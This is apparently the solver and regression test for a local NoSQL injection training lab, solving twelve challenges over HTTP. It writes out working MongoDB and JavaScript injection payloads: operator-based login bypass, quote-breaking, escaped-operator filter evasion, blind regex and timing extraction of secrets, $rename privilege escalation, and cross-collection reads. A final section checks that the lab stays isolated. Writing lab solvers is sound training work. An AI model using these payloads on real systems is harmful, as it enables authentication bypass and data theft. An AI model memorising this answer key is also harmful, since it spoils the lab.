#!/usr/bin/env python3
"""Solves every challenge of the NoSQL injection lab the intended way, over HTTP only.

    python3 labs/nosql-injection/tests/solve.py                  # all twelve
    python3 labs/nosql-injection/tests/solve.py desk committee   # only these

It is the lab's regression test and, read top to bottom, a compact walkthrough. Spoilers.
"""
import json
import os
import sys
import time

sys.path.insert(0, os.path.join(os.path.dirname(os.path.abspath(__file__)), "..", "..", "..", "tests"))
from labkit import Client, FLAG_RE, binary_search_number, binary_search_text  # noqa: E402

LAB = "nosql-injection"
APP = os.environ.get("NOSQL_APP_URL", "http://127.0.0.1:8380")
URLS = [APP]

web = Client(APP)
PASSWORD = "Sunday-2026x"
HEX = "0123456789abcdef"


def need(condition, message):
    if not condition:
        raise AssertionError(message)


def one_flag(text, what):
    found = set(FLAG_RE.findall(text))
    need(len(found) == 1, "%s: expected one flag, found %d in %r" % (what, len(found), text[-300:]))
    return found.pop()


def api(path, body, client=None, method="POST"):
    """Sends JSON to one of the /api endpoints."""
    return (client or web).request(method, path, json_body=body)


# 1 ---------------------------------------------------------------------------------------
def shelf():
    """?category[$ne]=x: PHP turns the brackets into {"$ne": "x"}, and the filter matches every shelf."""
    garden = web.get("/catalogue", {"category": "garden"})
    need(garden.status == 200 and "Wheelbarrow" in garden.text and not FLAG_RE.search(garden.text), "the garden shelf should be plain")
    return one_flag(web.get("/catalogue", {"category[$ne]": "x"}).text, "shelf")


# 2 ---------------------------------------------------------------------------------------
def desk():
    """password[$ne]=x in the sign-in form: any password that is not "x" is Odile's."""
    visitor = Client(APP)
    need(visitor.post("/desk", {"username": "odile", "password": "guess"}).status == 401, "a wrong password should be refused")
    return one_flag(visitor.post("/desk", {"username": "odile", "password[$ne]": "x"}).text, "desk")


# 3 ---------------------------------------------------------------------------------------
def ledger():
    """The code is pasted into JavaScript: close the quote and add a condition that is always true."""
    need(not FLAG_RE.search(web.get("/ledger", {"tool": "T-014"}).text), "a normal lookup should be plain")
    need(web.get("/ledger", {"tool": "'"}).status == 500, "a lone quote should break the JavaScript")
    return one_flag(web.get("/ledger", {"tool": "x' || '1'=='1"}).text, "ledger")


# 4 ---------------------------------------------------------------------------------------
def keys():
    """JSON carries objects: {"$ne": null} for the PIN, and $nin to step past the hooks already seen."""
    need(web.post("/api/keys/open", {"member": "bex", "pin[$ne]": "x"}).status == 415, "the cabinet should only read JSON")
    seen = []
    for _ in range(10):
        reply = api("/api/keys/open", {"member": {"$nin": seen}, "pin": {"$ne": None}})
        if reply.status != 200:
            break
        hook = reply.json()
        seen.append(hook["member"])
        if FLAG_RE.search(json.dumps(hook["hook"])):
            need(len(seen) > 1, "the first hook should not be the keyholder's")
            return one_flag(json.dumps(hook["hook"]), "keys")
    raise AssertionError("no hook had the keys: %r" % seen)


# 5 ---------------------------------------------------------------------------------------
def workshop():
    """The guard reads the text, the database reads the JSON: \\u0024 is a dollar sign only after decoding."""
    visitor = Client(APP)
    blocked = api("/api/workshop/unlock", {"member": "hollis", "code": {"$ne": None}}, visitor)
    need(blocked.status == 403, "a dollar sign should be blocked, got %d" % blocked.status)
    raw = b'{"member": "hollis", "code": {"\\u0024ne": null}}'
    opened = visitor.request("POST", "/api/workshop/unlock", data=raw, headers={"Content-Type": "application/json"})
    need(opened.status == 200, "the escaped operator should pass, got %d %s" % (opened.status, opened.text[:120]))
    return one_flag(visitor.get("/workshop").text, "workshop")


# 6 ---------------------------------------------------------------------------------------
def kiosk():
    """The query is glued together as JSON text: close the string, write "pin" again, and let $comment eat the rest."""
    need(web.post("/kiosk", {"card": "SH-0007", "pin": "x"}).status == 401, "a wrong PIN should be refused")
    need(web.post("/kiosk", {"card": "SH-0007", "pin": '"'}).status == 400, "a lone quote should break the JSON")
    need(web.post("/kiosk", {"card": "SH-0007", "pin[$ne]": "x"}).status == 400, "the kiosk should only take text")
    return one_flag(web.post("/kiosk", {"card": "SH-0007", "pin": '","pin":{"$ne":""},"$comment":"'}).text, "kiosk")


# 7 ---------------------------------------------------------------------------------------
def treasurer():
    """The page behind the emailed link says "valid" or "not valid": ask it with $regex, one character at a time."""
    visitor = Client(APP)
    need(visitor.post("/treasurer", {"username": "wren", "password[$ne]": "x"}).status == 401, "the sign-in should not take operators")
    visitor.post("/treasurer/forgot", {"username": "wren"})

    def valid(pattern):
        return visitor.get("/treasurer/reset", {"token[$regex]": pattern}).status == 200

    need(valid("^") and not valid("^g"), "the reset page should answer yes and no")
    need(visitor.post("/treasurer/reset", {"token[$ne]": "x", "password": PASSWORD}).status == 400, "saving should want the whole token")
    token = ""
    for _ in range(20):
        low, high = 0, 15  # which of the sixteen characters comes next: halve the range each time
        while low < high:
            middle = (low + high) // 2
            if valid("^%s[%s]" % (token, HEX[low:middle + 1])):
                high = middle
            else:
                low = middle + 1
        token += HEX[low]
    need(valid("^%s$" % token), "the token read is not the token: %s" % token)
    visitor.post("/treasurer/reset", {"token": token, "password": PASSWORD})
    return one_flag(visitor.post("/treasurer", {"username": "wren", "password": PASSWORD}).text, "treasurer")


# 8 ---------------------------------------------------------------------------------------
def card():
    """Only $set is checked. $rename moves a value the member may write into the field they may not."""
    visitor = Client(APP)
    visitor.post("/card", {"username": "solver%06x" % (int(time.time() * 1000) & 0xFFFFFF), "password": PASSWORD})
    mine = visitor.get("/api/card")
    need(mine.status == 200 and mine.json()["card"]["role"] == "member", "a new member should be a member")
    need(api("/api/card", {"$set": {"role": "committee"}}, visitor, "PATCH").status == 403, "$set role should be refused")
    need(api("/api/card", {"role": "committee"}, visitor, "PATCH").status == 400, "a patch without operators should be refused")
    need(api("/api/card", {"$set": {"phone": "committee"}}, visitor, "PATCH").status == 200, "phone should be mine to set")
    moved = api("/api/card", {"$rename": {"phone": "role"}}, visitor, "PATCH")
    need(moved.status == 200 and moved.json()["card"]["role"] == "committee", "the rename did not land: %s" % moved.text[:200])
    return one_flag(visitor.get("/card").text, "card")


# 9 ---------------------------------------------------------------------------------------
def stock():
    """Errors come back word for word: make the database fail on the hidden field and it quotes the value."""
    normal = api("/api/stock/search", {"filter": {"name": {"$regex": "drill", "$options": "i"}}})
    need(normal.status == 200 and normal.json()["count"] == 3 and "padlock" not in normal.text, "a normal search should be plain")
    dump = api("/api/stock/search", {"filter": {"$where": "throw new Error(JSON.stringify(this))"}})
    need(dump.status == 500 and "padlock" in dump.text, "the thrown document should come back in the error")
    return one_flag(api("/api/stock/search", {"filter": {"$expr": {"$toInt": "$padlock"}}}).text, "stock")


# 10 --------------------------------------------------------------------------------------
def reports():
    """A pipeline is not tied to its collection: $unionWith appends the documents of another one."""
    monthly = api("/api/reports/run", {"pipeline": [{"$group": {"_id": "$month", "loans": {"$sum": 1}}}]})
    need(monthly.status == 200 and monthly.json()["count"] == 12, "the sample report should give twelve months")
    need(api("/api/reports/run", {"pipeline": [{"$limit": 1}, {"$out": "copy"}]}).status == 403, "$out should be refused")
    return one_flag(api("/api/reports/run", {"pipeline": [{"$unionWith": "safe"}]}).text, "reports")


# 11 --------------------------------------------------------------------------------------
def newsletter():
    """Nothing to see, so the answer is the clock: sleep() runs only when the condition before it is true."""

    def read(pause):
        def slow(condition):
            number = "M-0001' && %s && sleep(%d) && '1'=='1" % (condition, pause)
            return web.post("/newsletter", {"number": number}).seconds > pause / 1000 * 0.7

        need(not slow("false"), "a false condition should come back at once")
        need(slow("true"), "a true condition should take as long as the sleep")
        length = binary_search_number(lambda n: slow("this.door_code.length > %d" % n), 0, 64)
        code = binary_search_text(lambda position, n: slow("this.door_code.charCodeAt(%d) > %d" % (position - 1, n)), length)
        return code if "'" not in code and slow("this.door_code == '%s'" % code) else None

    # a busy machine can make one quick answer look slow: check what was read, and read again more slowly if it is wrong
    code = read(250) or read(800)
    need(code, "the clock gave a different answer twice")
    return one_flag(code, "newsletter")


# 12 --------------------------------------------------------------------------------------
def committee():
    """The body is the filter: $ne passes the first step, and $where reads the field the second step wants."""
    visitor = Client(APP)
    need(api("/api/committee/login", {"username": "rowan", "password": "guess"}, visitor).status == 401, "a wrong password should be refused")
    need(api("/api/committee/verify", {"word": {"$ne": None}}, visitor).status == 401, "the second step should not open by itself")

    def yes(javascript):
        body = {"username": "rowan", "password": {"$ne": None}, "$where": javascript}
        return api("/api/committee/login", body, visitor).status == 200

    need(yes("true") and not yes("false"), "$where should decide the sign-in")
    need(api("/api/committee/verify", {"word": {"$ne": None}}, visitor).status == 401, "an operator is not a spare word")

    def read(expression):
        length = binary_search_number(lambda n: yes("%s.length > %d" % (expression, n)), 0, 200)
        return binary_search_text(lambda position, n: yes("%s.charCodeAt(%d) > %d" % (expression, position - 1, n)), length)

    fields = read("Object.keys(this).join(',')").split(",")
    hidden = [name for name in fields if name not in ("_id", "username", "name", "office", "seat", "password")]
    need(hidden == ["spare_words"], "expected one field that the page does not show, found %r" % fields)
    word = read("this.%s[0]" % hidden[0])
    opened = api("/api/committee/verify", {"word": word}, visitor)
    need(opened.status == 200, "the spare word was refused: %r" % word)
    return one_flag(visitor.get("/committee").text, "committee")


CHALLENGES = [
    ("shelf", shelf), ("desk", desk), ("ledger", ledger), ("keys", keys), ("workshop", workshop), ("kiosk", kiosk),
    ("treasurer", treasurer), ("card", card), ("stock", stock), ("reports", reports), ("newsletter", newsletter),
    ("committee", committee),
]


# What must NOT work: no room gives its flag to a plain visitor, and no room reaches into another's database.
def isolation():
    problems = []
    guest = Client(APP)
    for path in ("/", "/about", "/catalogue", "/ledger", "/desk", "/keys", "/workshop", "/kiosk", "/treasurer", "/treasurer/forgot",
                 "/treasurer/reset", "/card", "/stock", "/reports", "/newsletter", "/committee", "/api/card"):
        if FLAG_RE.search(guest.get(path).text):
            problems.append("%s shows a flag to a plain visitor" % path)
    for path in ("/lib/bootstrap.php", "/rooms/desk.php", "/docker/seed.php", "/../lib/bootstrap.php"):
        reply = guest.get(path)
        if reply.status == 200 and ("declare(" in reply.text or "flags" in reply.text):
            problems.append("%s is served" % path)
    if guest.post("/desk", {"username[$ne]": "x", "password": "guess"}).status != 401:
        problems.append("the desk lets a wrong password in")
    if FLAG_RE.search(guest.get("/ledger", {"tool": "x' || typeof db != 'undefined' || 'a'=='b"}).text):
        problems.append("the ledger's JavaScript can see the database object")
    for stage in ({"$merge": {"into": "safe"}}, {"$out": {"db": "sh_committee", "coll": "officers"}}):
        if api("/api/reports/run", {"pipeline": [{"$limit": 1}, stage]}, guest).status != 403:
            problems.append("a report may write with %s" % list(stage)[0])
    for pipeline in ([{"$unionWith": {"coll": "safe", "pipeline": [{"$merge": {"into": "copy"}}]}}],
                     [{"$limit": 1}, {"$lookup": {"from": {"db": "sh_committee", "coll": "officers"}, "pipeline": [], "as": "x"}}],
                     [{"$unionWith": "officers"}], [{"$unionWith": "sh_committee.officers"}]):
        reply = api("/api/reports/run", {"pipeline": pipeline}, guest)
        if "spare_words" in reply.text or '"copy"' in reply.text or reply.status == 500:
            problems.append("a report reached outside its database with %s" % json.dumps(pipeline)[:80])
    copied = api("/api/reports/run", {"pipeline": [{"$unionWith": "copy"}]}, guest)
    if copied.status != 200 or copied.json()["count"] != 36:
        problems.append("a report wrote a collection")
    quiet = [guest.post("/newsletter", {"number": number}).text for number in ("M-0001", "M-9999", "'", "x' || '1'=='1")]
    if len(set(quiet)) != 1:
        problems.append("the newsletter page gives different answers")
    if api("/api/committee/login", {"$where": "true"}, guest).status != 400:
        problems.append("the committee signs in without a username")
    if api("/api/card", {"$set": {"role": "committee"}}, guest, "PATCH").status != 401:
        problems.append("a card can be patched without signing in")
    return problems


def solve_all(only=None):
    """Returns (challenge, flag, seconds, error) rows, plus one row per isolation problem."""
    results = []
    for slug, solver in CHALLENGES:
        if only and slug not in only:
            continue
        started = time.monotonic()
        try:
            flag = solver()
            error = None if flag and FLAG_RE.fullmatch(flag) else "no flag came back"
        except Exception as problem:  # noqa: BLE001
            flag, error = None, "%s: %s" % (type(problem).__name__, problem)
        results.append((slug, flag, time.monotonic() - started, error))
    if not only:
        try:
            problems = isolation()
        except Exception as problem:  # noqa: BLE001
            problems = ["%s: %s" % (type(problem).__name__, problem)]
        results += [("isolation", None, 0.0, problem) for problem in problems]
    return results


if __name__ == "__main__":
    failed = 0
    for slug, flag, seconds, error in solve_all(set(sys.argv[1:])):
        if error:
            failed += 1
        print("%-4s %-14s %5.1fs  %s" % ("FAIL" if error else "ok", slug, seconds, error or flag or ""))
    sys.exit(1 if failed else 0)
